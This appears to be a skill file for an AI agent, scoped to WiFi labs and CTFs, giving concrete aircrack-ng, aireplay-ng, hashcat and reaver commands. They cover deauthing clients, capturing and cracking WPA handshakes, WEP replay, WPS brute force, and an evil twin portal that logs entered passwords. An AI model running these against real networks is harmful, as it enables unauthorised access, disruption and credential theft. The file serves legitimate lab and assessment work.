---
name: wireless-attacks
description: "WiFi lab attacks: monitor mode, handshakes, WPA cracking, evil twin."
version: 0.1.0
author: 0xzyd
license: MIT
platforms: [linux]
metadata:
  hermes:
    tags: [wifi, aircrack, wpa, wireless]
    related_skills: [password-attacks, infra-pentest]
---

# Wireless Attacks Skill

## When to Use
- WiFi assessments and lab/CTF wireless challenges (HTB WiFi, offline handshakes). Requires a monitor-mode-capable adapter (chipsets: Atheros AR9271, Ralink RT3070).

## Procedure
1. **Setup**: `airmon-ng check kill` (stop network manager conflicts) → `airmon-ng start <iface>` → confirm monitor mode via `iw dev`. If monitor mode fails, the adapter/driver is the blocker — don't fake it. *Done = `<iface>mon` exists.*
2. **Recon**: `airodump-ng <mon>` — note BSSID, channel, ESSID, encryption type, client stations. *Done = target table in notes.*
3. **Capture handshake (WPA/WPA2)**: lock `airodump-ng -c <ch> --bssid <bssid> -w cap <mon>` and deauth a station (`aireplay-ng -0 1 -a <bssid> -c <client> <mon>`). Watch the top-right "WPA handshake: <bssid>" appear. *Check = handshake line captured in cap file.*
4. **Crack**: `aircrack-ng -w rockyou.txt cap-01.cap`, or convert to hashcat format (`cap2hccapx` / hashcat `-m 22000`) for GPU. Reuse the `password-attacks` playbooks for wordlist strategy.
5. **WEP (if present)**: capture IVs (`--ivs`), `aireplay-ng -1 1` fake auth then `-3` arp replay, crack with `aircrack-ng` once IVs ≥ ~20k.
6. **Evil twin / captive portal labs**: hostapd + dnsmasq on the same adapter clone, serve a portal that logs the "password" entered — classic CTF variant. Validate the flow locally first (client connects, portal serves).
7. **WPS**: `reaver -i <mon> -b <bssid>` on WPS-enabled lab APs (slow; Pixie-Dust `--pixie-dust` first if vulnerable).

## Verification (MANDATORY)
1. Handshake-based claims: verify the capture contains an actual EAPOL pair (`aircrack-ng` confirming "1 handshake" or hashcat accepting the 22000 hash) — a deauth without EAPOL capture is noise, not progress.
2. Cracked key re-tested by connecting to the lab AP (or PMK verification) before declaring victory.
3. Every step's raw command output quoted in `wifi_notes.md`; tag `CONFIRMED` / `REJECTED`.

## Pitfalls
- Virtual machines often can't pass USB monitor-mode adapters properly — test the adapter on bare metal or a USB-passthrough VM before blaming the chipset.
- Channel hopping grabs nothing: always lock `-c <channel>` after recon.
- Some drivers dump packets with wrong checksums (ppi vs radiotap headers) — use `--output-format pcap` and check `tcpdump -r file` reads them.
- 5GHz APs need `-C` or per-channel sweeps; a 2.4GHz-only scan won't see them.

## Handoff
- Cracked hashes → `skills/password-attacks`.
- Internal network behind AP → `skills/network-pivot`.
- Report → `skills/bug-bounty-reporting`.

> Evidence discipline: quote the handshake capture path, the EAPOL frame count (4-msg complete), and the crack command line. A "cracked" claim without the recovered PSK working against a fresh association is REJECTED.
